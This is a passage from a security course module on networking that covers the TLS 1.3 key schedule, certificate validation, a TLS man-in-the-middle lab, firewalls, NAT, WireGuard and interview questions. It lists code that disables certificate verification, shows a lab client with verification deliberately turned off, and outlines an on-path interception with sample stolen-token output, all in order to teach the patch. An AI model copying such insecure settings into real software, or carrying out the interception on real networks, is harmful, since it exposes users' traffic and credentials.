        0 ──▶ HKDF-Extract ──▶ Master Secret
                               ├─ Derive-Secret(., "c ap traffic", CH..server Finished) ─▶ client_application_traffic_secret_0
                               ├─ Derive-Secret(., "s ap traffic", CH..server Finished) ─▶ server_application_traffic_secret_0
                               ├─ "exp master" (exporters), "res master" (resumption PSK)

  Derive-Secret(S, label, msgs) = HKDF-Expand-Label(S, label, Hash(msgs), Hash.length)
  key = HKDF-Expand-Label(traffic_secret, "key", "", key_len)
  iv  = HKDF-Expand-Label(traffic_secret, "iv",  "", 12)
```

Every secret is bound to the **transcript hash** of all messages so far. If an attacker changed anything in the ClientHello (say, removed strong cipher suites), the two sides would compute different keys and Finished would fail.

### 7.5 Server authentication: Certificate, CertificateVerify, Finished

1. **Certificate:** the server's chain (leaf first, then intermediates; the root is not sent).
2. **CertificateVerify:** the server signs, with the leaf's private key:
   ```
   0x20 × 64  ||  "TLS 1.3, server CertificateVerify"  ||  0x00  ||  Transcript-Hash(CH .. Certificate)
   ```
   The 64 spaces and the context string prevent cross-protocol signature reuse. This proves the server holds the private key **for this handshake**, so a replayed or copied certificate is useless.
3. **Finished:** `HMAC(finished_key, Transcript-Hash(...))` where `finished_key = HKDF-Expand-Label(server_handshake_traffic_secret, "finished", "", Hash.length)`. It proves both sides saw the same handshake.

### 7.6 Record protection

```
 TLSInnerPlaintext = content || content_type (1 byte) || zero padding
 nonce             = iv XOR (64-bit record sequence number, left-padded to 12 bytes)
 additional_data   = 17 03 03 || length(2)        (the record header)
 ciphertext        = AEAD-Encrypt(key, nonce, additional_data, TLSInnerPlaintext)
 on the wire:        17 03 03 <len> <ciphertext + 16-byte tag>
```

Implicit sequence numbers in the nonce mean that reordering, replaying or dropping records breaks decryption. The per-record nonce is never reused (Module 05 explains why AES-GCM nonce reuse is catastrophic).

### 7.7 0-RTT and resumption

After a first connection, the server issues a session ticket (a PSK). On reconnect the client can send **early data** (0-RTT) encrypted under the PSK in its first flight. The catch is that 0-RTT data **is replayable** (an attacker can resend the first flight), and it lacks forward secrecy relative to the PSK. Only allow idempotent requests (GET without side effects) as 0-RTT. Servers must reject or deduplicate otherwise (RFC 8446 §8).

### 7.8 Certificates and PKI

An X.509 certificate binds a **public key** to **names**, signed by an issuer:

```
Certificate:
    Version: 3
    Serial Number: 4f:1a:...
    Signature Algorithm: ecdsa-with-SHA256
    Issuer:  CN = Lab Root CA
    Validity: Not Before ... / Not After ...       (CA/B Forum max: 200 days since March 2026, 100 in 2027, 47 by 2029)
    Subject: CN = bank.test
    Subject Public Key Info: id-ecPublicKey P-256  04:...
    X509v3 extensions:
        Subject Alternative Name: DNS:bank.test     ← the names that count (CN is legacy, ignored by browsers)
        Extended Key Usage: TLS Web Server Authentication
        Basic Constraints: CA:FALSE
        Authority Key Identifier / Subject Key Identifier
        Authority Information Access: OCSP / CA Issuers URLs
        CT Precertificate SCTs                      ← proof it was logged in Certificate Transparency
```

**What a correct client verifies** (RFC 5280 path validation + RFC 6125/9525 name checks):

1. Build a chain from the leaf to a **trust anchor** in the local store, with every signature valid.
2. Every cert is within its validity period.
3. Intermediates have `basicConstraints CA:TRUE` (and path-length limits); the leaf has the right `keyUsage`/`extendedKeyUsage` (serverAuth); name constraints are respected.
4. **The leaf's SAN matches the hostname the client intended** (not the IP it happened to connect to, and not whatever the server says). Wildcards cover exactly one label (`*.bank.test` matches `www.bank.test`, not `a.b.bank.test` or `bank.test`).
5. Revocation (OCSP/CRL; in practice browsers use pushed CRL sets, and short-lived certs are replacing revocation).
6. Browsers also require **Certificate Transparency** SCTs.

**Certificate Transparency (CT):** every publicly trusted cert must be logged in public append-only Merkle-tree logs. You can't stop a rogue CA from issuing a cert for your domain, but you can *see* it. Monitor CT for your domains. **CAA** DNS records restrict which CAs may issue for your domain.

### 7.9 How TLS breaks: verification bugs and MITM

**Vulnerable client** (lab `vulnerable/client.py`):

```python
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
ctx.check_hostname = False        # don't check SAN against bank.test
ctx.verify_mode = ssl.CERT_NONE   # don't check the chain at all
```

The same bug, in other ecosystems:

```
requests.get(url, verify=False)                       # Python
curl -k / --insecure                                  # shell
&tls.Config{InsecureSkipVerify: true}                 # Go
https.request({rejectUnauthorized: false})            # Node
NODE_TLS_REJECT_UNAUTHORIZED=0                        # Node, process-wide!
TrustManager that accepts all / HostnameVerifier returning true   # Java/Android
```

**Exploit** (lab `exploit/mitm.py`): be on-path (ARP spoofing, rogue AP, DNS poisoning), accept the victim's TLS with *any* certificate, read the plaintext, forward upstream over a properly verified connection.

```
[mitm] captured -> Bearer s3cr3t-session-token-4242
[victim] client got: HTTP/1.0 200 OK          ← victim notices nothing
EXPLOIT SUCCEEDED
```

The lab uses two attacker certificates to show both failure modes:
- **self-signed for bank.test:** defeats clients that skip chain validation.
- **CA-issued for attacker.test:** defeats clients that validate the chain but **not the hostname**. This bug is sneakier, because "the certificate is valid" is true. It just isn't *bank.test's* certificate. Several high-profile libraries and apps shipped exactly this bug (see "The Most Dangerous Code in the World", Georgiev et al., 2012).

**Patched client:**

```python
ctx = ssl.create_default_context(cafile="ca.pem")   # CERT_REQUIRED + check_hostname=True
ctx.minimum_version = ssl.TLSVersion.TLSv1_2
with ctx.wrap_socket(raw, server_hostname="bank.test") as s: ...
```

**Why the patch is sufficient (for this attacker):** to pass, the MITM must present a chain to a trusted root whose SAN includes bank.test *and* sign the transcript with its key. Without the real server's private key or a mis-issued cert, they can't.

**What it doesn't cover:** mis-issuance or a rogue root in the trust store (corporate TLS inspection, malware-installed roots), compromised endpoints, and SSL stripping before TLS starts. Defenses: CT monitoring and CAA; **pinning** for apps you fully control (pin the SPKI of your own intermediate or key, with backup pins); **HSTS** (`Strict-Transport-Security: max-age=63072000; includeSubDomains; preload`) to stop first-request downgrade to HTTP.

**Detection:** static analysis for the patterns above (Semgrep/CodeQL rules); a test that the client *fails* against a self-signed server (the lab's test.sh is that test); CT monitoring; TLS fingerprinting (JA3/JA4) anomalies on egress.

### 7.10 Other TLS attacks (historical, but interviewers love them)

| Attack | Year | Root cause | Status in 1.3 |
|---|---|---|---|
| BEAST | 2011 | CBC with predictable IV (TLS 1.0) | CBC removed |
| CRIME / BREACH | 2012/13 | Compression + secrets + attacker-controlled data → length oracle | TLS compression removed (BREACH is HTTP-level: still relevant) |
| Lucky13, POODLE | 2013/14 | CBC padding oracles (Module 05), SSLv3 | CBC removed |
| Heartbleed | 2014 | OpenSSL buffer over-read in heartbeat (implementation bug, Module 04) | N/A (implementation) |
| FREAK, Logjam | 2015 | Downgrade to export-grade RSA/DH | Transcript signed; no export suites |
| ROBOT | 2017 | RSA PKCS#1 v1.5 decryption oracle (Bleichenbacher 1998) | RSA key exchange removed |
| Raccoon | 2020 | DH timing side channel | Fixed DH removed |

---

## 8. Firewalls and NAT

### 8.1 Packet filtering and stateful inspection

A **stateless** filter matches each packet on its own (src/dst IP, port, protocol, flags). A **stateful** firewall tracks connections (Linux `conntrack`): it allows replies belonging to connections it saw being established, and drops unsolicited inbound packets.

```
 Linux netfilter (iptables/nftables) path for a packet:

   in ──▶ PREROUTING ──▶ routing ──▶ INPUT ──▶ local process
          (raw, mangle,    decision     (filter)        │
           nat: DNAT)         │                         ▼
                              └──▶ FORWARD ──▶ POSTROUTING ──▶ out
                                   (filter)    (nat: SNAT/MASQUERADE)
                                                      ▲
                     local process ──▶ OUTPUT ────────┘
```

A minimal host firewall with nftables:

```
table inet filter {
  chain input {
    type filter hook input priority 0; policy drop;       # default deny
    ct state established,related accept                   # replies to our own connections
    ct state invalid drop
    iif lo accept
    tcp dport 22 ip saddr 10.0.0.0/8 accept               # SSH only from the admin range
    tcp dport { 80, 443 } accept
    icmp type { echo-request, destination-unreachable, time-exceeded } limit rate 10/second accept
  }
  chain output { type filter hook output priority 0; policy accept; }   # consider egress filtering too
}
```

Firewall pitfalls:
- **Egress is usually wide open.** Malware calls out over 443; SSRF reaches the metadata service. Egress allowlists for servers are among the highest-value and least-deployed controls.
- **Docker bypasses host firewall rules**: it inserts its own DNAT rules for published ports, before the `INPUT` chain (use the `DOCKER-USER` chain).
- **IPv6 forgotten:** an `iptables` rule set with no `ip6tables` equivalent leaves everything open over IPv6. Use `inet` tables in nftables.
- **Cloud security groups** are stateful firewalls too. `0.0.0.0/0` on port 22/3389/6379/9200 is a top breach cause.

### 8.2 NAT

**Source NAT (SNAT/masquerade)** rewrites private source addresses to the router's public one and tracks the mapping (`192.168.1.20:51515 ↔ 203.0.113.5:40001`). Inbound packets with no mapping are dropped, which is why NAT *behaves* like a stateful firewall for unsolicited inbound traffic. **But NAT is not a security boundary by design:** port forwards, UPnP (devices punching their own holes), NAT traversal (STUN/ICE, used by WebRTC), IPv6 (often globally routable with no NAT), and outbound connections initiated by compromised hosts all go straight through. **Destination NAT (DNAT)** maps a public port to an internal host:port (port forwarding, load balancers).

---

## 9. VPNs and WireGuard

A VPN creates an encrypted, authenticated tunnel and makes remote hosts appear on (or route to) a private network.

| | IPsec (IKEv2 + ESP) | OpenVPN | WireGuard |
|---|---|---|---|
| Layer | L3 (in-kernel ESP) | L3/L2 over TLS (userspace) | L3 (in-kernel) |
| Handshake | IKEv2: negotiated suites, certs/PSK/EAP | TLS | Noise_IKpsk2, fixed crypto |
| Crypto | Negotiable (and historically misconfigurable) | Negotiable via TLS | Curve25519, ChaCha20-Poly1305, BLAKE2s, SipHash, HKDF; no negotiation |
| Code size | Large | ~100k+ LoC | ~4k LoC kernel module |

### 9.1 WireGuard's design

```
 [Interface]
 PrivateKey = <client X25519 private>
 Address    = 10.8.0.2/32
 [Peer]
 PublicKey  = <server X25519 public>     ← identity = public key, like SSH
 Endpoint   = vpn.example.com:51820
 AllowedIPs = 10.8.0.0/24                ← cryptokey routing
 PersistentKeepalive = 25
```

- **Identity is a static public key.** No certificates, no usernames. Key distribution is your problem (Tailscale/Headscale/Netbird add a control plane for that).
- **Cryptokey routing:** `AllowedIPs` is both a routing table (outbound: which peer gets packets for 10.8.0.0/24) and an ACL (inbound: a packet decrypted from peer X is accepted only if its inner source IP is in X's AllowedIPs). That makes spoofing inner addresses impossible.
- **Handshake:** Noise IK in 1 round trip. The initiator already knows the responder's static key. Ephemeral keys give forward secrecy. An optional pre-shared key is mixed in as a post-quantum hedge. Keys rotate every 2 minutes.
- **Stealth and DoS resistance:** it doesn't respond at all to unauthenticated packets, so it's invisible to scanners. Under load it replies with a **cookie** (a MAC of the source IP), and the initiator must echo it, which proves the source IP is real before the expensive Curve25519 work happens (like SYN cookies).
- **No crypto agility:** if a primitive breaks, a new protocol version replaces the whole suite. That's a deliberate trade-off against the downgrade and misconfiguration bugs that agility causes (Module 05 discusses agility).

### 9.2 VPNs in a modern security architecture

A traditional VPN puts a device "inside" the network, which brings back the implicit-trust problem: a compromised laptop on the VPN can reach everything. **Zero-trust networking** (BeyondCorp, Module 15) moves the decision to each request: authenticate the user *and* the device, authorize per application, with an identity-aware proxy in front of each app. WireGuard-based meshes with per-node ACLs (Tailscale ACLs) are a middle ground.

---

## 10. Reading traffic: a field guide

```bash
# everything to/from one host, without DNS lookups, with hex+ASCII
tcpdump -i eth0 -nn -X host 93.184.216.34
# only SYNs (scan detection)
tcpdump -nn 'tcp[tcpflags] & (tcp-syn|tcp-ack) == tcp-syn'
# DNS
tcpdump -nn -i any udp port 53 -vv
# TLS ClientHellos (first byte of TCP payload is 0x16, handshake type 0x01)
tcpdump -nn 'tcp port 443 and (tcp[((tcp[12:1] & 0xf0) >> 2):1] = 0x16)'
# which process listens where
ss -lntup
# ARP / neighbor cache
ip neigh show
# the conntrack table
conntrack -L
# TLS details for a server
openssl s_client -connect example.com:443 -servername example.com -showcerts </dev/null
# decrypt your own TLS in Wireshark
SSLKEYLOGFILE=/tmp/keys.log curl https://example.com
```

---

## Defense-in-depth summary

| Control | Layer | Stops what | Does NOT stop what |
|---|---|---|---|
| 802.1X, port security, DAI, RA Guard | L2 | Rogue devices, ARP/NDP spoofing, MAC flooding on managed networks | Attacks from authenticated hosts; Wi-Fi without client isolation |
| BCP 38 ingress filtering | L3 (ISP) | Spoofed-source traffic leaving a network (reflection DDoS) | Non-spoofed floods; your own network if peers don't filter |
| Stateful firewall / security groups, default deny | L3/L4 | Unsolicited inbound to unintended ports | Attacks over allowed ports; egress abuse if egress is open |
| Egress allowlisting | L3/L4/L7 | C2 callbacks, exfiltration, SSRF to arbitrary hosts | Exfil over allowed destinations (DNS, cloud storage) |
| SYN cookies, rate limits, scrubbing | L4 | SYN floods, simple volumetric attacks | Application-layer floods; huge DDoS without upstream help |
| Resolver hardening (random port/TXID, 0x20, validation) | DNS | Off-path cache poisoning | On-path forgery; compromised resolver |
| DNSSEC validation | DNS | Forged records, even on-path | Unsigned zones; stub↔resolver leg; availability mistakes |
| DoH/DoT to a trusted resolver | DNS transport | Eavesdropping and tampering on the local network | A malicious resolver; resolver↔authoritative leg |
| TLS with full verification | L5-7 | Eavesdropping, tampering, impersonation by on-path attackers | Mis-issued certs, rogue roots, compromised endpoints, metadata leakage (SNI without ECH, sizes, timing) |
| HSTS preload | HTTP | SSL stripping on first visit | Non-browser clients; subdomains not covered |
| CT monitoring + CAA | PKI | Undetected mis-issuance for your domains | Mis-issuance by a CA you allow; doesn't block, only detects |
| mTLS / WireGuard between services | L3/L4-7 | Spoofing between services, lateral movement via the network | Compromised workloads with valid keys; authz bugs |
| Attack-surface scanning vs allowlist | Ops | Forgotten listeners (lab 02.1) | Vulns in allowed services |

---

## Common mistakes engineers make

1. **Disabling certificate verification "temporarily."** `verify=False` survives into production more often than not. Fix the trust store instead (`REQUESTS_CA_BUNDLE`, `SSL_CERT_FILE`, add the internal CA properly).
2. **Checking the chain but not the hostname** in custom TLS code (Java `HostnameVerifier`, OpenSSL without `X509_VERIFY_PARAM_set1_host`, Go custom `VerifyPeerCertificate` that forgets `VerifyHostname`).
3. **Binding to 0.0.0.0** by default, especially debug servers, metrics endpoints, Redis, Elasticsearch, Jupyter.
4. **Trusting source IPs** for authentication: "requests from 10.0.0.0/8 are admins", `X-Forwarded-For` taken at face value.
5. **Treating NAT or the VPC as a firewall/boundary** and skipping service authentication.
6. **Leaving egress open** on servers, which turns SSRF and RCE into full exfiltration.
7. **Forgetting IPv6:** host firewalls for IPv4 only; unmanaged SLAAC/DHCPv6 enabling mitm6-style attacks.
8. **Blocking all ICMP** and breaking PMTUD, then "fixing" it by lowering MTU everywhere.
9. **Building protocols on UDP without anti-amplification**, for example a response much bigger than the request to an unvalidated source address.
10. **Assuming TLS hides everything:** SNI, IPs, packet sizes and timing still leak (traffic analysis can identify pages and even keystrokes).
11. **Accepting 0-RTT for non-idempotent requests.**
12. **Logging DNS nowhere.** DNS logs are a cheap, high-value detection source.

---

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [02.1 Port scanning & the forgotten debug port](labs/port-scan/LAB.md) | Write a connect() scanner with banner grabbing, compare it with a raw SYN scan, loot an exposed debug console, then fix the host | Easy | 1-2 h |
| [02.2 DNS cache poisoning](labs/dns-poisoning/LAB.md) | Poison a resolver with a fixed source port and sequential TXIDs from off-path; patch with RFC 5452 defenses | Medium | 2-3 h |
| [02.3 TLS MITM](labs/tls-mitm/LAB.md) | Build a PKI with openssl, MITM a client that skips verification with a self-signed cert and a wrong-host cert, then patch it | Easy-Medium | 1-2 h |

Run all checks: `make test-labs M=02`.

---

## Interview questions

<details>
<summary><b>1. What happens, at the network level, when you type https://bank.example into a browser?</b></summary>

URL parse, HSTS check (upgrade to https if preloaded). DNS: browser cache, OS stub, recursive resolver (possibly DoH), root → TLD → authoritative, returns A/AAAA (and HTTPS RR with ALPN/ECH keys). ARP/NDP for the gateway MAC if needed. TCP three-way handshake to port 443 (or QUIC over UDP for HTTP/3). TLS 1.3: ClientHello with SNI, key share, ALPN; ServerHello with key share; both derive handshake keys; server sends encrypted Certificate, CertificateVerify, Finished; the client validates the chain to a trusted root, SAN matches bank.example, CT SCTs, validity; sends Finished. HTTP request over the encrypted channel; cookies sent per SameSite/Secure rules. Mention which steps an on-path attacker can interfere with: DNS (unless DNSSEC/DoH), TCP RST, but not TLS content if verification is correct.
</details>

<details>
<summary><b>2. Explain ARP spoofing and how you'd defend a corporate LAN against it.</b></summary>

ARP maps IP to MAC on a segment without authentication, and hosts accept unsolicited replies. An attacker sends forged replies claiming the gateway's IP is at their MAC (and the victim's IP to the gateway), enables forwarding, and becomes on-path. Defenses: DHCP snooping + Dynamic ARP Inspection on managed switches, 802.1X so that only authenticated devices join, client isolation/private VLANs, and above all end-to-end encryption with authentication (TLS everywhere, SMB signing, no LLMNR/NBT-NS) so that being on-path yields nothing useful. Detect with arpwatch/Zeek: IP→MAC changes for the gateway.
</details>

<details>
<summary><b>3. Connect scan vs SYN scan: what's the difference on the wire, and which one shows up in application logs?</b></summary>

Connect scan uses the OS `connect()`: full SYN, SYN/ACK, ACK, then close. The application's `accept()` returns, so it can log the connection. SYN scan crafts a SYN with a raw socket, reads SYN/ACK (open) or RST (closed), and never completes. The scanner's kernel sends RST because it has no socket for that connection. The application never sees it, though firewalls/IDS do. SYN needs root/CAP_NET_RAW. Filtered ports give no reply or ICMP unreachable in both.
</details>

<details>
<summary><b>4. Describe DNS cache poisoning and the Kaminsky attack. What fixed it, and what didn't?</b></summary>

A resolver accepts the first response matching TXID, ports and question. Off-path attackers spray forged responses hoping to match before the real one. With a fixed source port only the 16-bit TXID was unknown. Kaminsky's insight: query random nonexistent subdomains to get unlimited races, and use the authority/additional sections to hijack the delegation for the whole zone. Fix: source-port randomization (about 2^16 more entropy), stricter bailiwick rules, 0x20 case randomization, and later DNS cookies. These don't stop on-path attackers or port-inference side channels (SAD DNS). DNSSEC fixes data authenticity; DoT/DoH protect the stub-resolver hop.
</details>

<details>
<summary><b>5. Walk through the TLS 1.3 handshake. Where is forward secrecy and where is server authentication?</b></summary>

ClientHello (random, suites, key_share with an ephemeral X25519 key, supported_versions, SNI), ServerHello (its ephemeral key_share). Both compute ECDHE and derive handshake traffic secrets via HKDF over the transcript. The server then sends encrypted EncryptedExtensions, Certificate, CertificateVerify (signature with the cert's private key over the transcript hash) and Finished (HMAC over the transcript). The client verifies chain and hostname and the signature, then sends Finished. Forward secrecy comes from the ephemeral ECDHE keys being deleted after the handshake: a later theft of the server's long-term key doesn't decrypt past sessions. Authentication comes from CertificateVerify plus certificate validation.
</details>

<details>
<summary><b>6. What exactly must a TLS client verify about the server certificate? Which check do people most often skip?</b></summary>

Chain to a trusted root with valid signatures, validity dates, CA basicConstraints and path length, key usage/EKU serverAuth, name constraints, the hostname matching a SAN (wildcard rules), revocation status, and CT SCTs in browsers. People most often skip the hostname check: they validate "it's a real certificate" but not "it's the certificate for the host I meant", which any attacker with a cert for their own domain defeats (lab 02.3 scenario B).
</details>

<details>
<summary><b>7. Why did TLS 1.3 remove RSA key exchange?</b></summary>

With RSA key exchange, the client encrypts the premaster secret to the server's long-term RSA key. Steal that key later and you decrypt every recorded session: no forward secrecy. RSA PKCS#1 v1.5 decryption has also produced a long line of padding-oracle attacks (Bleichenbacher 1998, ROBOT 2017). TLS 1.3 requires ephemeral (EC)DHE, so forward secrecy is guaranteed, and keeps RSA only for signatures (preferably PSS).
</details>

<details>
<summary><b>8. What is SNI and why does it matter for privacy? What's ECH?</b></summary>

Server Name Indication is the hostname in the ClientHello so that a server hosting many sites picks the right cert. It's sent in plaintext, so network observers learn which site you visit even with TLS 1.3. Encrypted Client Hello encrypts an inner ClientHello (with the real SNI) using a public key published in DNS (HTTPS RR), while the outer ClientHello shows a generic front-end name. Needs DoH/DNSSEC-ish trust for the key to be meaningful.
</details>

<details>
<summary><b>9. How do SYN cookies work?</b></summary>

Instead of storing a half-open connection on SYN, the server encodes the needed state in its initial sequence number: a keyed hash of the 4-tuple and a coarse timestamp, plus an encoded MSS. It allocates nothing. When the ACK arrives with ack = ISN+1, the server recomputes and checks the hash, then creates the connection. Spoofed SYNs therefore consume no memory. Trade-offs: limited TCP options in the cookie (newer implementations stash some in timestamps).
</details>

<details>
<summary><b>10. Is NAT a firewall?</b></summary>

No, though it acts like one for unsolicited inbound IPv4 because unmapped packets are dropped. It's not designed as a security control: port forwards, UPnP, NAT traversal, IPv6 global addressing, and any outbound connection from a compromised host bypass it. Use an explicit stateful firewall with default-deny, including for IPv6.
</details>

<details>
<summary><b>11. What makes reflection/amplification DDoS possible, and how is it mitigated?</b></summary>

UDP services that answer unauthenticated requests with much larger responses (DNS ANY/DNSSEC, NTP monlist, memcached, SSDP, CLDAP), combined with IP source spoofing. The attacker sends small requests with the victim's IP as source; reflectors flood the victim. Mitigations: BCP 38 at networks, disabling or rate-limiting amplifying features (response rate limiting in DNS, no monlist, memcached not on UDP), anti-amplification in protocol design (QUIC's 3× limit), and upstream scrubbing/anycast for victims.
</details>

<details>
<summary><b>12. How would you design a protocol over UDP so that it can't be used for amplification?</b></summary>

Don't send more than about the request size to an unvalidated address. Validate the source address with a stateless cookie/token round trip (like QUIC Retry, DTLS HelloVerifyRequest, WireGuard cookies) before doing expensive work or sending large responses. Pad client initial messages so responses aren't larger (QUIC requires 1200-byte Initial packets). Rate-limit per source.
</details>

<details>
<summary><b>13. What does DNSSEC protect, and what doesn't it?</b></summary>

It protects the authenticity and integrity of DNS data from the zone owner to a validating resolver, including authenticated denial of existence (NSEC/NSEC3), even against on-path attackers. It doesn't provide confidentiality, doesn't protect the stub-to-resolver leg unless the stub validates, doesn't help for unsigned zones, and adds availability risk from operational errors.
</details>

<details>
<summary><b>14. Explain how WireGuard prevents a peer from spoofing another peer's tunnel IP.</b></summary>

Cryptokey routing: each peer's public key is associated with AllowedIPs. After decrypting a packet with peer X's session keys, WireGuard checks that the inner source IP is within X's AllowedIPs, and drops it otherwise. Outbound, the destination IP selects which peer's keys to use. So an inner IP is cryptographically bound to the key that sent it.
</details>

<details>
<summary><b>15. Your service only accepts requests from the internal load balancer's IP. Is that enough?</b></summary>

No. Anything that can send from (or through) that IP, such as other tenants of the LB, SSRF through any service behind it, or a compromised host in the subnet (for one-way attacks), gets in. It also doesn't identify the end user. Use mTLS or signed tokens between LB and service (or a mesh), authenticate the user at the app layer, and keep the IP restriction as attack-surface reduction only.
</details>

<details>
<summary><b>16. What is 0-RTT in TLS 1.3 and what risk does it introduce?</b></summary>

On resumption, the client sends application data in its first flight, encrypted with a key derived from a PSK from a previous session. That data can be replayed by an attacker who captures the flight, and it lacks forward secrecy relative to the PSK. Only allow idempotent requests in 0-RTT, or use server-side anti-replay (single-use tickets, a ClientHello recording window). Many deployments disable it for APIs.
</details>

<details>
<summary><b>17. What is DNS rebinding and how do you defend a local service against it?</b></summary>

A malicious site's domain first resolves to the attacker's server, which serves JS. Then (TTL 0) it resolves to 127.0.0.1 or an internal IP. The browser treats both as the same origin, so the JS can read responses from the internal service. Defenses: validate the Host header against an allowlist, require authentication even on localhost services (random tokens like Jupyter), use HTTPS with proper certs, resolvers/browsers that block public→private rebinding, and Private Network Access preflights in Chromium.
</details>

<details>
<summary><b>18. How would you detect a port scan and a DNS tunneling channel in your network?</b></summary>

Port scan: one source contacting many distinct ports or hosts in a short window with mostly failed connections (Zeek conn.log states S0/REJ/RSTO, firewall deny logs, NetFlow fan-out). DNS tunneling: long or high-entropy subdomain labels, high query volume to one second-level domain, unusual record types (TXT, NULL), many unique subdomains per domain, a client talking to external DNS directly instead of corporate resolvers. Baseline and alert on outliers.
</details>

---

## Further reading

- RFC 9293 (TCP, 2022), RFC 768 (UDP), RFC 791 (IPv4), RFC 826 (ARP), RFC 6528 (ISN randomization), RFC 5961 (blind in-window attacks), RFC 4987 (SYN flooding and mitigations).
- RFC 1034/1035 (DNS), RFC 5452 (resilience against forged answers), RFC 4033-4035 (DNSSEC), RFC 7858 (DoT), RFC 8484 (DoH), RFC 7873 (DNS cookies); Dan Kaminsky, "Black Ops 2008"; Man et al., "DNS Cache Poisoning Attack Reloaded" (SAD DNS, CCS 2020).
- RFC 8446 (TLS 1.3), RFC 5869 (HKDF), RFC 5280 (X.509 path validation), RFC 9525 (service identity in TLS), RFC 6962/9162 (Certificate Transparency), RFC 8659 (CAA). The Illustrated TLS 1.3 Connection: <https://tls13.xargs.org/>.
- Georgiev et al., ["The Most Dangerous Code in the World: Validating SSL Certificates in Non-Browser Software"](https://crypto.stanford.edu/~dabo/pubs/abstracts/ssl-client-bugs.html) (CCS 2012).
- Jason Donenfeld, ["WireGuard: Next Generation Kernel Network Tunnel"](https://www.wireguard.com/papers/wireguard.pdf) (NDSS 2017); the Noise Protocol Framework.
- RFC 9000 (QUIC) §8 (address validation, anti-amplification).
- Nmap Network Scanning, Gordon Lyon: <https://nmap.org/book/>.
- W. Richard Stevens, *TCP/IP Illustrated, Vol. 1* (2nd ed., Fall & Stevens).

---

## Ethics & legal note

Scanning, spoofing and intercepting traffic on networks you don't own or aren't explicitly authorized to test is illegal in most jurisdictions (CFAA, Computer Misuse Act, and wiretap/interception laws, which can apply even to "just looking" at traffic). ARP spoofing on a shared Wi-Fi or office network intercepts other people's communications. Never do it outside an isolated lab. Internet-wide scanning, even when legal, generates abuse complaints. Everything in these labs binds to 127.0.0.1. If you extend them to a VM network, keep it host-only or on a dedicated isolated segment. For real targets, use bug bounty programs and penetration-test engagements with written scope and authorization.
